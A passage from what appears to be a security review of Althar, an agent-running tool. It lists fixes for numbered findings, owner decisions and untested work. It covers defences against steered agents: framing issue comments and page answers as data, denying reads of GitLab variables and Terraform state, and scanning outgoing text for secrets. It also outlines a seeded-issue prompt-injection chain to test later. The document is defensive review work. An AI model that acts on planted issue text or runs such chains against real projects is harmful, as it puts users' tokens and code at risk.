9. **First install asks.** The first setup of a newly added repository shows its command and waits once; a fork's install runs with scripts off. Closes F4.
10. **Land #1203, then extend it:** hold Codex (refuse to start, or start it in a copy without `.codex`), refuse agents that cannot switch project config off as an outside review's lead, cover the reviewer role, and hash the keys that widen (`sandbox.*`, `env`, `permissions.*`). Stop building `excludedCommands` from the repository's script bodies. Closes F5, F6, F22, part of F23.
11. **Frame what comes from outside.** Page answers, check-log wakes and issue comments line-quoted and marked as data; a member filter on automation events; `keep_note` on a person's turn only. Closes F18, F20, F28, part of F17.
12. **Read denylist for the API fallback.** GitLab variables, secure files, Terraform state and triggers; a contents read outside the project's repositories asks. Closes F19.
13. **Bind the word to the act.** One message authorises the calls it names, once; `personsWords` and `wordsOf` name a message. Narrows F16.
14. **Outgoing text is scanned for secrets** before a comment, reply or description goes up. Narrows F7.
15. **IPC tidy-up.** A `mine` and frame check inside `answer` / `hear`; grants only for paths main saw from a drop or dialog; `reachesAlthar` decides on the resolved address. Closes F26, F27.
16. **Docs made true** (the drift list above), and a one-page "what Althar protects you from and what it doesn't".
17. **Later:** the git token through an askpass helper (F25); signed packages and Actions pinned by SHA; telemetry switches.

## Decisions for the person

- Is "permissive by default" meant to cover a steered agent, or only a mistaken one? F2 and F3 are open by decision; fixes 2 and 8 change that decision.
- Is a repository the person adds trusted to run its install? (F4, fix 9.)
- Should leads carry the person's exported code-host tokens? (F14.)
- May a lead comment on issues and reply on its pull request at once, as a project note here already asks for? (F7.)

## Not done

- No chain was run end to end; DEV-109 says those need an explicit go-ahead. The natural first one: a seeded issue in a throwaway project that leads a lead to `record_setup` and a marker file.
- No keyring call, no read of any real credential or profile file.
- Not read: Codex's own Linux sandbox (what it lets through of `/proc` and Unix sockets), the Codex and OpenCode request titles, the desktop's "start from issue" flow, the `computer` tool's host side.
- What each agent CLI does with each repository settings key was taken from Althar's code and comments, not from the CLIs.
- Deep dives 6–8 of DEV-109 (supply chain, privacy, scorecard) are untouched beyond the P2 recheck.
